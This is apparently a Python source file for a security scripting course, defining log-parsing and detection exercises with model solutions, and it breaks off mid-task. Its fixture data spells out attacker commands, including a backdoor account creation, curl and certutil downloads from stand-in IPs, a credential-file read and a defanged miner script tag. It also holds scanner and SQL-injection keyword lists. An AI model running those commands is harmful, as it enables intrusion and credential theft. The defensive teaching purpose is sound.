"""Script Lab tasks - levels 4-6: CSV/JSON, encoding, hashing, folders, regex hunting, first detections."""
import hashlib
import json
from collections import Counter, defaultdict
from datetime import timedelta

from . import data as D
from .tasks_core import S, task

SCANNERS = ["nikto", "sqlmap", "nmap", "gobuster", "masscan"]

# ================================================================== LEVEL 4
task("scanner_hunt", 4, "Scanner hunt", "Regex & parsing", ["split on quotes", "user-agent field", "any-of matching"],
     """In access.log the User-Agent is the LAST quoted part of each line, e.g. "sqlmap/1.8.2#stable (https://sqlmap.org)".
Find every client IP (1st field) that sent a request whose User-Agent contains one of these tool names, in any case:
  nikto  sqlmap  nmap  gobuster  masscan
Print each IP once, in the order it first appears.""",
     lambda rng, p: (lambda r: ({"access.log": D.text(r[0])},
                                D.text(dict.fromkeys(x["ip"] for x in r[1] if any(s in x["ua"].lower() for s in SCANNERS)))))(D.access_log(rng)),
     {"python": [
         S("Split each line on the double-quote character. The pieces alternate outside/inside quotes; the User-Agent is "
           "piece index 5. Print it.", 'with open("access.log") as f:\n    for line in f:\n        print(line.split(\'"\')[5])'),
         S("any() is True if at least one test is True. Check each tool name against the lowercased User-Agent, and print the IP.",
           'tools = ["nikto", "sqlmap", "nmap", "gobuster", "masscan"]\nwith open("access.log") as f:\n    for line in f:\n'
           '        ua = line.split(\'"\')[5].lower()\n        if any(t in ua for t in tools):\n            print(line.split()[0])'),
         S("Only print each IP the first time.",
           'tools = ["nikto", "sqlmap", "nmap", "gobuster", "masscan"]\nseen = set()\nwith open("access.log") as f:\n    for line in f:\n'
           '        ua = line.split(\'"\')[5].lower()\n        ip = line.split()[0]\n        if any(t in ua for t in tools) and ip not in seen:\n'
           '            seen.add(ip)\n            print(ip)'),
     ], "bash": [
         S("awk -F'\"' splits on quotes instead of spaces, so $6 is the User-Agent. Print it.", "awk -F'\"' '{print $6}' access.log"),
         S("tolower() + a regex with | (OR) checks all the tool names at once. Print field 1 of the split-on-spaces line... "
           "but we split on quotes, so take the IP from $1 with another split.",
           "awk -F'\"' 'tolower($6) ~ /nikto|sqlmap|nmap|gobuster|masscan/ {split($1, a, \" \"); print a[1]}' access.log"),
         S("Remove repeats in order.",
           "awk -F'\"' 'tolower($6) ~ /nikto|sqlmap|nmap|gobuster|masscan/ {split($1, a, \" \"); print a[1]}' access.log | awk '!seen[$0]++'"),
     ], "powershell": [
         S("-split '\"' cuts on quotes; index 5 is the User-Agent.", "Get-Content access.log | ForEach-Object { ($_ -split '\"')[5] }"),
         S("-match is case-INSENSITIVE, and a regex with | means OR. Output the IP (first space-separated field) for matches, "
           "then drop repeats.",
           "Get-Content access.log | ForEach-Object {\n    $ua = ($_ -split '\"')[5]\n    if ($ua -match 'nikto|sqlmap|nmap|gobuster|masscan') { ($_ -split ' ')[0] }\n"
           "} | Select-Object -Unique"),
     ]},
     why="Scanner traffic is reconnaissance. The IPs go to the block list and into the incident timeline.")

CSV_USERS = ["alice", "bob", "carol", "dave", "erin", "frank"]


def _transfers(rng):
    rows = [(rng.choice(CSV_USERS), D.public_ip(rng), rng.randint(1000, 400_000_000)) for _ in range(rng.randint(15, 30))]
    return D.text(["user,dest,bytes"] + [f"{u},{d},{b}" for u, d, b in rows]), rows


def _csv_totals(rng, p):
    txt, rows = _transfers(rng)
    tot = defaultdict(int)
    for u, d, b in rows:
        tot[u] += b
    return {"transfers.csv": txt}, D.text(f"{u} {tot[u]}" for u in sorted(tot))


task("csv_totals", 4, "Who moved the most data?", "Structured data", ["CSV with headers", "sum per key"],
     """transfers.csv is a proxy export with columns  user,dest,bytes  (first line is the header).
Print  USER TOTAL_BYTES  for each user, sorted by user A-Z.""",
     _csv_totals,
     {"python": [
         S("csv.DictReader turns each row into a dictionary keyed by the header names. Print the rows.",
           'import csv\n\nwith open("transfers.csv", newline="") as f:\n    for row in csv.DictReader(f):\n        print(row)'),
         S("Values from CSV are TEXT. int() turns '1024' into the number 1024. defaultdict(int) starts every new user at 0.",
           'import csv\nfrom collections import defaultdict\n\ntotals = defaultdict(int)\nwith open("transfers.csv", newline="") as f:\n'
           '    for row in csv.DictReader(f):\n        totals[row["user"]] += int(row["bytes"])\nfor user in sorted(totals):\n    print(user, totals[user])'),
     ], "bash": [
         S("awk -F, splits on commas. NR>1 skips the header line (NR is the line number). Print user and bytes.",
           "awk -F, 'NR>1 {print $1, $3}' transfers.csv"),
         S("An awk array can sum per key: t[$1] += $3. The END block loops over the array. Pipe to sort for A-Z. "
           "(%d prints a whole number - plain print might switch huge numbers to 1.2e+09 style.)",
           "awk -F, 'NR>1 {t[$1] += $3} END {for (u in t) printf \"%s %d\\n\", u, t[u]}' transfers.csv | sort"),
     ], "powershell": [
         S("Import-Csv reads a CSV into objects - each column becomes a property.", "Import-Csv transfers.csv"),
         S("Group by user and add up the bytes. [long] converts the text to a big number. Measure-Object -Sum adds them.",
           "Import-Csv transfers.csv | Group-Object user | Sort-Object Name | ForEach-Object {\n"
           "    $sum = ($_.Group | ForEach-Object { [long]$_.bytes } | Measure-Object -Sum).Sum\n    \"$($_.Name) $sum\"\n}"),
     ]},
     why="Data exfiltration hunting starts with 'who sent the most data out?'",
     bugs={"python": ('import csv\nfrom collections import defaultdict\n\ntotals = defaultdict(int)\nwith open("transfers.csv", newline="") as f:\n'
                      '    for row in csv.DictReader(f):\n        totals[row["user"]] += row["bytes"]\nfor user in sorted(totals):\n    print(user, totals[user])\n',
                      "CSV values are text: you can't add text to a number. Convert with int(row[\"bytes\"]).")})


def _csv_big(rng, p):
    txt, rows = _transfers(rng)
    lim = int(p["MB"]) * 1_000_000
    return {"transfers.csv": txt}, D.text(f"{u} {d} {b}" for u, d, b in rows if b > lim)


task("csv_big", 4, "Uploads over «MB» MB", "Structured data", ["CSV", "number comparison"],
     """transfers.csv has columns  user,dest,bytes. List every row where bytes is MORE than «MB» MB (1 MB = 1000000 bytes here).
Print  USER DEST BYTES  for each, in file order.""",
     _csv_big,
     {"python": [
         S("Read with csv.DictReader and compare int(row['bytes']) with «MB» * 1000000.",
           'import csv\n\nlimit = «MB» * 1000000\nwith open("transfers.csv", newline="") as f:\n    for row in csv.DictReader(f):\n'
           '        if int(row["bytes"]) > limit:\n            print(row["user"], row["dest"], row["bytes"])'),
     ], "bash": [
         S("awk compares numbers directly. NR>1 skips the header.", "awk -F, 'NR>1 && $3 > «MB»*1000000 {print $1, $2, $3}' transfers.csv"),
     ], "powershell": [
         S("Import-Csv, filter with Where-Object, convert bytes with [long].",
           "Import-Csv transfers.csv | Where-Object { [long]$_.bytes -gt «MB»*1000000 } |\n    ForEach-Object { \"$($_.user) $($_.dest) $($_.bytes)\" }"),
     ]},
     params=lambda rng: {"MB": rng.choice([50, 100, 200])},
     why="A threshold on upload size is a classic DLP / exfiltration rule.",
     bugs={"powershell": ("Import-Csv transfers.csv | Where-Object { $_.bytes -gt «MB»*1000000 } |\n    ForEach-Object { \"$($_.user) $($_.dest) $($_.bytes)\" }\n",
                          "$_.bytes is TEXT, so -gt compares text ('9' > '10'). Convert first: [long]$_.bytes.")})

RULES = ["brute_force_ssh", "powershell_encoded", "impossible_travel", "malware_hash_match", "dns_tunneling", "new_admin_account", "port_scan"]


def _alerts(rng, p):
    ids = rng.sample(range(10000, 99999), rng.randint(8, 16))
    alerts = [{"id": i, "severity": rng.choice(["low", "medium", "high", "high"]), "rule": rng.choice(RULES), "host": rng.choice(D.HOSTS)} for i in ids]
    if not any(a["severity"] == p["SEV"] for a in alerts):
        alerts[0]["severity"] = p["SEV"]
    txt = "[\n" + ",\n".join("  " + json.dumps(a) for a in alerts) + "\n]\n"
    return {"alerts.json": txt}, D.text(f"{a['id']} {a['rule']}" for a in sorted(alerts, key=lambda a: a["id"]) if a["severity"] == p["SEV"])


task("json_sev", 4, "«SEV» severity alerts (JSON)", "Structured data", ["JSON", "list of objects", "sort by a number"],
     """alerts.json is a SIEM export: a JSON list of alerts, one alert object per line, like
  {"id": 48213, "severity": "high", "rule": "port_scan", "host": "web01"}
Print  ID RULE  for every alert with severity «SEV», sorted by id (lowest first).""",
     _alerts,
     {"python": [
         S("json.load reads the whole file into Python lists and dictionaries. Print the first alert.",
           'import json\n\nwith open("alerts.json") as f:\n    alerts = json.load(f)\nprint(alerts[0])'),
         S("Keep the «SEV» ones (a list comprehension), sort them by a['id'], and print.",
           'import json\n\nwith open("alerts.json") as f:\n    alerts = json.load(f)\nhits = [a for a in alerts if a["severity"] == "«SEV»"]\n'
           'for a in sorted(hits, key=lambda a: a["id"]):\n    print(a["id"], a["rule"])'),
     ], "bash": [
         S("Bash has no JSON reader built in (analysts usually install 'jq'). This file has one alert per line, so grep works: "
           "keep the «SEV» lines.", "grep '\"severity\": \"«SEV»\"' alerts.json"),
         S("sed -E with two ( ) groups pulls out the id and the rule; \\1 \\2 prints them. Then sort -n sorts numerically.",
           "grep '\"severity\": \"«SEV»\"' alerts.json | sed -E 's/.*\"id\": ([0-9]+).*\"rule\": \"([^\"]+)\".*/\\1 \\2/' | sort -n"),
     ], "powershell": [
         S("ConvertFrom-Json turns JSON text into objects. -Raw reads the file as one string (needed for JSON).",
           "$alerts = Get-Content alerts.json -Raw | ConvertFrom-Json\n$alerts[0]"),
         S("Filter on severity, sort on id, print.",
           "$alerts = Get-Content alerts.json -Raw | ConvertFrom-Json\n$alerts | Where-Object { $_.severity -eq '«SEV»' } | Sort-Object id |\n"
           "    ForEach-Object { \"$($_.id) $($_.rule)\" }"),
     ]},
     params=lambda rng: {"SEV": rng.choice(["high", "medium"])},
     why="Most security tools export JSON. Reading it is a daily task.")

PHRASES = ["net user backdoor P4ssw0rd /add", "whoami /priv", "curl http://198.51.100.23/stage2.sh", "powershell -nop -w hidden",
           "ipconfig /all", "type C:\\Users\\Public\\creds.txt", "nltest /domain_trusts", "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"]
task("b64_decode", 4, "Decode Base64", "Hashing & encoding", ["Base64", "bytes vs text"],
     """encoded.txt holds Base64 strings an attacker left in a script, one per line. Decode each line and print the
decoded text, one per line, in order.""",
     lambda rng, p: (lambda P: ({"encoded.txt": D.text(D.b64(x) for x in P)}, D.text(P)))([rng.choice(PHRASES) for _ in range(rng.randint(3, 6))]),
     {"python": [
         S("base64.b64decode turns Base64 text into BYTES. .decode() turns bytes into a normal string. strip() removes the newline.",
           'import base64\n\nwith open("encoded.txt") as f:\n    for line in f:\n        print(base64.b64decode(line.strip()).decode())'),
     ], "bash": [
         S("base64 -d decodes. Do it line by line; the decoded text has no newline at the end, so add one with echo.",
           'while read -r line; do\n  echo "$line" | base64 -d\n  echo\ndone < encoded.txt'),
     ], "powershell": [
         S("[Convert]::FromBase64String gives bytes; [Text.Encoding]::UTF8.GetString turns them into text.",
           "Get-Content encoded.txt | ForEach-Object {\n    [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($_))\n}"),
     ]},
     why="Base64 hides commands from a quick glance - and from naive keyword alerts. Decoding is step one.")


def _hash(rng, p):
    data = rng.randbytes(rng.randint(100, 5000))
    return {"sample.bin": data}, hashlib.sha256(data).hexdigest() + "\n"


task("sha256_file", 4, "Hash the evidence", "Hashing & encoding", ["read bytes", "SHA-256", "lowercase hex"],
     """sample.bin is a suspicious file. Print its SHA-256 hash in lowercase hex (64 characters) - that's what you
search for in threat intel.""",
     _hash,
     {"python": [
         S("Open in BINARY mode ('rb') - hashes are calculated on raw bytes. hashlib.sha256(...).hexdigest() gives lowercase hex.",
           'import hashlib\n\nwith open("sample.bin", "rb") as f:\n    print(hashlib.sha256(f.read()).hexdigest())'),
     ], "bash": [
         S("sha256sum prints 'hash  filename'. Keep the first field.", "sha256sum sample.bin | awk '{print $1}'"),
     ], "powershell": [
         S("Get-FileHash defaults to SHA256 and returns UPPERCASE hex; .ToLower() fixes that.", "(Get-FileHash sample.bin -Algorithm SHA256).Hash.ToLower()"),
     ]},
     why="Hashes identify files exactly: you search them in threat intel and record them as evidence.",
     bugs={"python": ('import hashlib\n\nwith open("sample.bin", "rb") as f:\n    print(hashlib.md5(f.read()).hexdigest())\n',
                      "That's MD5 (32 characters). The task asks for SHA-256: hashlib.sha256.")})

# ================================================================== LEVEL 5
task("hourly", 5, "Events per hour", "Fields & tallies", ["slicing text", "time buckets"],
     """Count app.log lines per HOUR. The time is the 2nd field (HH:MM:SS). Print  HH COUNT  for each hour that has events,
sorted by hour.""",
     lambda rng, p: (lambda L: ({"app.log": D.text(L)}, D.text(f"{h} {n}" for h, n in sorted(Counter(l.split()[1][:2] for l in L).items()))))(
         D.app_log(rng, rng.randint(60, 120))),
     {"python": [
         S("Field index 1 is the time. [:2] keeps the first two characters - the hour.", 'with open("app.log") as f:\n    for line in f:\n        print(line.split()[1][:2])'),
         S("Count and print sorted.", 'from collections import Counter\n\ncounts = Counter()\nwith open("app.log") as f:\n    for line in f:\n'
           '        counts[line.split()[1][:2]] += 1\nfor hour in sorted(counts):\n    print(hour, counts[hour])'),
     ], "bash": [
         S("cut -c1-2 keeps characters 1 to 2.", "awk '{print $2}' app.log | cut -c1-2"),
         S("Count them.", "awk '{print $2}' app.log | cut -c1-2 | sort | uniq -c | awk '{print $2, $1}'"),
     ], "powershell": [
         S(".Substring(0, 2) keeps the first 2 characters.", "Get-Content app.log | ForEach-Object { ($_ -split ' ')[1].Substring(0, 2) }"),
         S("Group, sort, print.", "Get-Content app.log | ForEach-Object { ($_ -split ' ')[1].Substring(0, 2) } |\n"
           "    Group-Object | Sort-Object Name | ForEach-Object { \"$($_.Name) $($_.Count)\" }"),
     ]},
     why="Activity at 03:00 from a 9-to-5 account stands out the moment you bucket by hour.")

LOGNAMES = ["app02.log", "bastion.log", "db01.log", "mail01.log", "web01.log", "fw01.log", "dc01.log"]


def _multi(rng, p):
    files, exp = {}, []
    for name in sorted(rng.sample(LOGNAMES, rng.randint(3, 6))):
        lines = D.app_log(rng)[: rng.randint(3, 25)]
        files[f"logs/{name}"] = D.text(lines)
        exp.append(f"{name} {len(lines)}")
    files["logs/README.txt"] = "Exported from the log collector.\n"
    return files, D.text(exp)


task("multi_files", 5, "A folder of logs", "Files & folders", ["list a folder", "wildcards", "count lines per file"],
     """The logs/ folder holds one .log file per server (and a README.txt you should ignore).
For every .log file print  FILENAME LINECOUNT  (just the name, not the folder), sorted by filename.""",
     _multi,
     {"python": [
         S("glob.glob('logs/*.log') lists the matching paths. Print them sorted.", 'import glob\n\nfor path in sorted(glob.glob("logs/*.log")):\n    print(path)'),
         S("os.path.basename keeps just the file name. Count lines by summing 1 per line.",
           'import glob\nimport os\n\nfor path in sorted(glob.glob("logs/*.log")):\n    with open(path) as f:\n        n = sum(1 for line in f)\n'
           '    print(os.path.basename(path), n)'),
     ], "bash": [
         S("A for loop over a wildcard visits each matching file (already in A-Z order).", 'for f in logs/*.log; do\n  echo "$f"\ndone'),
         S("basename strips the folder; wc -l < file prints just the line count.", 'for f in logs/*.log; do\n  echo "$(basename "$f") $(wc -l < "$f")"\ndone'),
     ], "powershell": [
         S("Get-ChildItem lists files; -Filter *.log keeps the logs.", "Get-ChildItem logs -Filter *.log | Sort-Object Name"),
         S("For each file, count its lines with @(Get-Content).Count.",
           "Get-ChildItem logs -Filter *.log | Sort-Object Name | ForEach-Object {\n    \"$($_.Name) $(@(Get-Content $_.FullName).Count)\"\n}"),
     ]},
     why="Evidence rarely comes as one file. Scripts that walk a folder save hours.")

IOC_LIKE = ["http://paypa1secure.net/login", "https://cdn-update.top/a.exe", "185.220.101.7", "evil-docs.xyz", "http://198.51.100.23/stage2.sh",
            "https://drive.copperline.com/share", "203.0.113.50", "update.microsoft.com"]
task("defang", 5, "Defang indicators", "Regex & parsing", ["string replace", "order of operations"],
     """Before pasting indicators into a ticket or chat you DEFANG them so nobody clicks them by accident.
For each line of iocs.txt print the defanged version:
  - every . becomes [.]
  - http becomes hxxp   (so https becomes hxxps)
Example:  http://evil.top/a.exe  ->  hxxp://evil[.]top/a[.]exe""",
     lambda rng, p: (lambda L: ({"iocs.txt": D.text(L)}, D.text(x.replace(".", "[.]").replace("http", "hxxp") for x in L)))(
         rng.sample(IOC_LIKE, rng.randint(4, 7))),
     {"python": [
         S("str.replace(old, new) replaces EVERY occurrence. Chain two replaces. strip() drops the newline first.",
           'with open("iocs.txt") as f:\n    for line in f:\n        print(line.strip().replace(".", "[.]").replace("http", "hxxp"))'),
     ], "bash": [
         S("sed s/old/new/g replaces all matches. In a regex . means 'any character', so escape it as \\. ; [ needs no escape "
           "on the replacement side.", "sed -e 's/\\./[.]/g' -e 's/http/hxxp/g' iocs.txt"),
     ], "powershell": [
         S(".Replace() on a string is plain text (no regex) - perfect here.", "Get-Content iocs.txt | ForEach-Object { $_.Replace('.', '[.]').Replace('http', 'hxxp') }"),
     ]},
     why="Defanging is standard etiquette in every SOC ticket, chat and threat report.",
     bugs={"bash": ("sed -e 's/./[.]/g' -e 's/http/hxxp/g' iocs.txt\n", "In a regex an unescaped . matches ANY character, so every character gets replaced. Escape it: \\.")})


def _sqli(rng, p):
    lines, rows = D.access_log(rng, sqli=rng.randint(2, 5))
    bad = ("union", "%27", "sleep(", "or%201=1")
    return {"access.log": D.text(lines)}, D.text(f"{r['ip']} {r['path']}" for r in rows if any(b in r["path"].lower() for b in bad))


task("sqli_hunt", 5, "SQL injection hunt", "Detection logic", ["URL field", "multiple indicators", "case-insensitive"],
     """Find SQL injection attempts in access.log. The requested URL is the 7th space-separated field.
A request is an attempt if its URL contains any of these (ignore case):  union   %27   sleep(   or%201=1
Print  IP URL  for every attempt, in log order.""",
     _sqli,
     {"python": [
         S("Pull out IP (index 0) and URL (index 6).", 'with open("access.log") as f:\n    for line in f:\n        parts = line.split()\n        print(parts[0], parts[6])'),
         S("Lowercase the URL and test each indicator with any().",
           'bad = ["union", "%27", "sleep(", "or%201=1"]\nwith open("access.log") as f:\n    for line in f:\n        parts = line.split()\n'
           '        url = parts[6]\n        if any(b in url.lower() for b in bad):\n            print(parts[0], url)'),
     ], "bash": [
         S("awk: tolower($7) ~ /.../ with | for OR. ( needs escaping in a regex: \\(.",
           "awk 'tolower($7) ~ /union|%27|sleep\\(|or%201=1/ {print $1, $7}' access.log"),
     ], "powershell": [
         S("-match ignores case. In a regex ( must be escaped as \\(.",
           "Get-Content access.log | ForEach-Object {\n    $p = $_ -split ' '\n    if ($p[6] -match 'union|%27|sleep\\(|or%201=1') { \"$($p[0]) $($p[6])\" }\n}"),
     ]},
     why="%27 is an encoded quote ('). UNION SELECT and SLEEP() are classic injection payloads - a 200 response means trouble.")

TUNNEL_DOMAINS = ["dnsexfil.top", "cdn-check.xyz", "t.badns.cc"]
NORMAL_Q = ["www.google.com", "login.microsoftonline.com", "outlook.office365.com", "updates.copperline.com", "api.github.com",
            "intranet.copperline.com", "time.windows.com", "fonts.gstatic.com"]


def _dns(rng, p):
    n = int(p["N"])
    lines, exp = [], []
    for t in D.times(rng, rng.randint(40, 80), (1, 20)):
        client = f"10.20.1.{rng.randint(100, 140)}"
        if rng.random() < 0.25:
            lab = "".join(rng.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(rng.randint(n - 6, n + 30)))
            q = f"{lab}.{rng.choice(TUNNEL_DOMAINS)}"
        else:
            q = rng.choice(NORMAL_Q)
        lines.append(f"{t:%H:%M:%S} {client} {q} {rng.choice(['A', 'A', 'TXT', 'AAAA'])}")
        if len(q.split(".")[0]) > n:
            exp.append(q)
    return {"dns.log": D.text(lines)}, D.text(dict.fromkeys(exp))


task("dns_long", 5, "DNS tunnelling: long labels", "Detection logic", ["split on dots", "string length", "dedupe"],
     """dns.log lines are:  TIME CLIENT QUERY TYPE
Data smuggled out over DNS shows up as very long random first labels (the part before the first dot).
Print every QUERY whose first label is LONGER than «N» characters - each once, in first-seen order.""",
     _dns,
     {"python": [
         S("The query is field index 2. split('.')[0] is the first label; len() is its length. Print both.",
           'with open("dns.log") as f:\n    for line in f:\n        q = line.split()[2]\n        print(len(q.split(".")[0]), q)'),
         S("Keep the long ones, print each once.",
           'seen = set()\nwith open("dns.log") as f:\n    for line in f:\n        q = line.split()[2]\n        if len(q.split(".")[0]) > «N» and q not in seen:\n'
           '            seen.add(q)\n            print(q)'),
     ], "bash": [
         S("awk's split() cuts a string into an array; length() measures text.", "awk '{split($3, a, \".\"); print length(a[1]), $3}' dns.log"),
         S("Filter and dedupe.", "awk '{split($3, a, \".\"); if (length(a[1]) > «N») print $3}' dns.log | awk '!seen[$0]++'"),
     ], "powershell": [
         S("-split '\\.' (dot escaped - -split uses regex) and .Length.",
           "Get-Content dns.log | ForEach-Object {\n    $q = ($_ -split ' ')[2]\n    if (($q -split '\\.')[0].Length -gt «N») { $q }\n} | Select-Object -Unique"),
     ]},
     params=lambda rng: {"N": rng.choice([20, 25, 30])},
     why="DNS is allowed almost everywhere, which makes it a favourite channel for exfiltration and C2.",
     bugs={"powershell": ("Get-Content dns.log | ForEach-Object {\n    $q = ($_ -split ' ')[2]\n    if (($q -split '.')[0].Length -gt «N») { $q }\n} | Select-Object -Unique\n",
                          "-split uses a REGEX, and . means any character - so it splits everywhere. Escape it: -split '\\.'")})

# ================================================================== LEVEL 6
SITE = ["index.html", "about.html", "contact.html", "css/style.css", "css/print.css", "js/app.js", "js/menu.js", "admin/login.php",
        "admin/config.php", "img/logo.svg", "api/items.php"]
ADDED = ["uploads/shell.php", "js/jquery.min.js", "img/.hidden.php", "admin/backdoor.php", "cache.tmp"]


def _fim(rng, p):
    def content(path):
        return f"<!-- {path} -->\n" + "".join(rng.choice("abcdefghij \n") for _ in range(rng.randint(40, 300)))
    base = {x: content(x) for x in SITE}
    cur = dict(base)
    changes = []
    for x in rng.sample(SITE, rng.randint(1, 3)):
        cur[x] = base[x] + "<!-- injected by attacker (training marker): miner loader -->\n<script src=\"hxxps://cdn-update[.]top/m.js\"></script>\n"
        changes.append((x, "MODIFIED"))
    for x in rng.sample([s for s in SITE if s not in dict(changes)], rng.randint(0, 2)):
        del cur[x]
        changes.append((x, "MISSING"))
    for x in rng.sample(ADDED, rng.randint(1, 2)):
        cur[x] = content(x)
        changes.append((x, "NEW"))
    files = {"baseline.txt": D.text(f"{hashlib.sha256(v.encode()).hexdigest()}  {k}" for k, v in sorted(base.items()))}
    files.update({f"site/{k}": v for k, v in cur.items()})
    return files, D.text(f"{s} {x}" for x, s in sorted(changes))


task("fim", 6, "File integrity monitor", "Files & folders", ["walk folders", "hash every file", "compare two dictionaries"],
     """Build a tiny file integrity monitor. baseline.txt lists the known-good SHA-256 of every file under site/:
  <hash><two spaces><path>        (paths are relative to site/, with forward slashes, e.g. css/style.css)
Compare the CURRENT files in site/ (all subfolders) with the baseline and print one line per change, sorted by path:
  MODIFIED <path>   in both, hash changed
  MISSING <path>    in the baseline, gone from disk
  NEW <path>        on disk, not in the baseline""",
     _fim,
     {"python": [
         S("Load the baseline into a dictionary {path: hash}. split('  ', 1) splits once on the two spaces.",
           'baseline = {}\nwith open("baseline.txt") as f:\n    for line in f:\n        digest, path = line.rstrip("\\n").split("  ", 1)\n        baseline[path] = digest\nprint(baseline)'),
         S("os.walk('site') visits every folder. Build the same kind of dictionary for the current files. relpath gives the path "
           "relative to site/; on Windows it uses backslashes, so swap them for /.",
           'import hashlib\nimport os\n\nbaseline = {}\nwith open("baseline.txt") as f:\n    for line in f:\n        digest, path = line.rstrip("\\n").split("  ", 1)\n'
           '        baseline[path] = digest\n\ncurrent = {}\nfor root, dirs, files in os.walk("site"):\n    for name in files:\n'
           '        full = os.path.join(root, name)\n        rel = os.path.relpath(full, "site").replace(os.sep, "/")\n        with open(full, "rb") as f:\n'
           '            current[rel] = hashlib.sha256(f.read()).hexdigest()\nprint(current)'),
         S("Compare: every path in either dictionary (| joins two key sets). Collect (path, status) pairs, sort, print.",
           'import hashlib\nimport os\n\nbaseline = {}\nwith open("baseline.txt") as f:\n    for line in f:\n        digest, path = line.rstrip("\\n").split("  ", 1)\n'
           '        baseline[path] = digest\n\ncurrent = {}\nfor root, dirs, files in os.walk("site"):\n    for name in files:\n'
           '        full = os.path.join(root, name)\n        rel = os.path.relpath(full, "site").replace(os.sep, "/")\n        with open(full, "rb") as f:\n'
           '            current[rel] = hashlib.sha256(f.read()).hexdigest()\n\nchanges = []\nfor path in baseline.keys() | current.keys():\n'
           '    if path not in current:\n        changes.append((path, "MISSING"))\n    elif path not in baseline:\n        changes.append((path, "NEW"))\n'
           '    elif baseline[path] != current[path]:\n        changes.append((path, "MODIFIED"))\nfor path, status in sorted(changes):\n    print(status, path)'),
     ], "bash": [
         S("declare -A makes an associative array (a dictionary). read -r h p splits each baseline line into hash and path.",
           'declare -A base\nwhile read -r h p; do base[$p]=$h; done < baseline.txt\necho "${#base[@]} files in baseline"'),
         S("Hash every current file: find lists them, sha256sum hashes them. Strip the leading ./ (and a * that some builds add).",
           'declare -A base cur\nwhile read -r h p; do base[$p]=$h; done < baseline.txt\n'
           'while read -r h p; do p=${p#\\*}; cur[${p#./}]=$h; done < <(cd site && find . -type f -exec sha256sum {} +)\n'
           'for p in "${!cur[@]}"; do echo "$p ${cur[$p]}"; done'),
         S("Compare both ways. Print 'path STATUS', sort by path, then swap the columns.",
           'declare -A base cur\nwhile read -r h p; do base[$p]=$h; done < baseline.txt\n'
           'while read -r h p; do p=${p#\\*}; cur[${p#./}]=$h; done < <(cd site && find . -type f -exec sha256sum {} +)\n'
           '{\n  for p in "${!base[@]}"; do\n    if [[ -z "${cur[$p]}" ]]; then echo "$p MISSING"\n    elif [[ "${cur[$p]}" != "${base[$p]}" ]]; then echo "$p MODIFIED"; fi\n  done\n'
           '  for p in "${!cur[@]}"; do\n    [[ -z "${base[$p]}" ]] && echo "$p NEW"\n  done\n} | sort | awk \'{print $2, $1}\''),
     ], "powershell": [
         S("Load the baseline into a hashtable. -split '  ', 2 splits once on the two spaces.",
           "$base = @{}\nGet-Content baseline.txt | ForEach-Object {\n    $h, $p = $_ -split '  ', 2\n    $base[$p] = $h\n}\n$base"),
         S("Hash every file under site (-Recurse -File; -Force includes hidden ones). Make the path relative by cutting off the "
           "full path of site, and turn \\ into /.",
           "$base = @{}\nGet-Content baseline.txt | ForEach-Object {\n    $h, $p = $_ -split '  ', 2\n    $base[$p] = $h\n}\n"
           "$root = (Resolve-Path site).Path\n$cur = @{}\nGet-ChildItem site -Recurse -File -Force | ForEach-Object {\n"
           "    $rel = $_.FullName.Substring($root.Length + 1).Replace('\\', '/')\n    $cur[$rel] = (Get-FileHash $_.FullName -Algorithm SHA256).Hash.ToLower()\n}\n$cur"),
         S("Compare both ways, collect objects, sort by path and print.",
           "$base = @{}\nGet-Content baseline.txt | ForEach-Object {\n    $h, $p = $_ -split '  ', 2\n    $base[$p] = $h\n}\n"
           "$root = (Resolve-Path site).Path\n$cur = @{}\nGet-ChildItem site -Recurse -File -Force | ForEach-Object {\n"
           "    $rel = $_.FullName.Substring($root.Length + 1).Replace('\\', '/')\n    $cur[$rel] = (Get-FileHash $_.FullName -Algorithm SHA256).Hash.ToLower()\n}\n"
           "$out = @()\nforeach ($p in $base.Keys) {\n    if (-not $cur.ContainsKey($p)) { $out += [pscustomobject]@{ Path = $p; Status = 'MISSING' } }\n"
           "    elseif ($cur[$p] -ne $base[$p]) { $out += [pscustomobject]@{ Path = $p; Status = 'MODIFIED' } }\n}\n"
           "foreach ($p in $cur.Keys) {\n    if (-not $base.ContainsKey($p)) { $out += [pscustomobject]@{ Path = $p; Status = 'NEW' } }\n}\n"
           "$out | Sort-Object Path | ForEach-Object { \"$($_.Status) $($_.Path)\" }"),
     ]},
     why="FIM is how you catch a web shell dropped on a server or a config file quietly edited.")

IOCS = ["185.220.101.7", "198.51.100.23", "203.0.113.50", "cdn-update.top", "paypa1secure.net", "evil-docs.xyz", "45.88.198.144", "micros0ft-login.com"]
GOOD = [("www.google.com", "142.250.72.4"), ("outlook.office365.com", "52.96.165.18"), ("updates.copperline.com", "198.18.4.20"),
        ("api.github.com", "140.82.112.6"), ("fonts.gstatic.com", "142.250.72.3")]


def _sweep(rng, p):
    iocs = rng.sample(IOCS, 5)
    bad_pairs = [(iocs[i], D.public_ip(rng)) if not iocs[i][0].isdigit() else (f"host{i}.cdn.example", iocs[i]) for i in range(5)]
    hits = Counter()
    lines = []
    users = rng.sample(D.STAFF, 5)
    for t in D.times(rng, rng.randint(50, 90), (1, 40)):
        if rng.random() < 0.2:
            k = rng.randrange(3)       # only some IOCs ever show up
            host, ip = bad_pairs[k]
        else:
            host, ip = rng.choice(GOOD)
        lines.append(f"{t:%H:%M:%S} {rng.choice(users)} {host} {ip} {rng.randint(300, 90000)}")
        for i in iocs:
            if i in (host, ip):
                hits[i] += 1
    return {"iocs.txt": D.text(iocs), "proxy.log": D.text(lines)}, D.text(f"{i} {hits[i]}" for i in iocs if hits[i])


task("ioc_sweep", 6, "IOC sweep", "Detection logic", ["load a list into a set", "match fields", "count per indicator"],
     """Threat intel sent indicators (IPs and domains), one per line in iocs.txt. proxy.log lines are:
  TIME USER DEST_HOST DEST_IP BYTES
A line is a HIT for an indicator if the indicator equals its DEST_HOST or its DEST_IP.
For each indicator that has at least one hit print  INDICATOR HITS , in the order of iocs.txt.""",
     _sweep,
     {"python": [
         S("Read the indicators into a list (strip the newlines). Then count hits in a Counter.",
           'from collections import Counter\n\nwith open("iocs.txt") as f:\n    iocs = [line.strip() for line in f if line.strip()]\nhits = Counter()\n'
           'with open("proxy.log") as f:\n    for line in f:\n        t, user, host, ip, size = line.split()\n        for i in iocs:\n'
           '            if i == host or i == ip:\n                hits[i] += 1\nprint(hits)'),
         S("Print in iocs.txt order, only those with hits.",
           'from collections import Counter\n\nwith open("iocs.txt") as f:\n    iocs = [line.strip() for line in f if line.strip()]\nhits = Counter()\n'
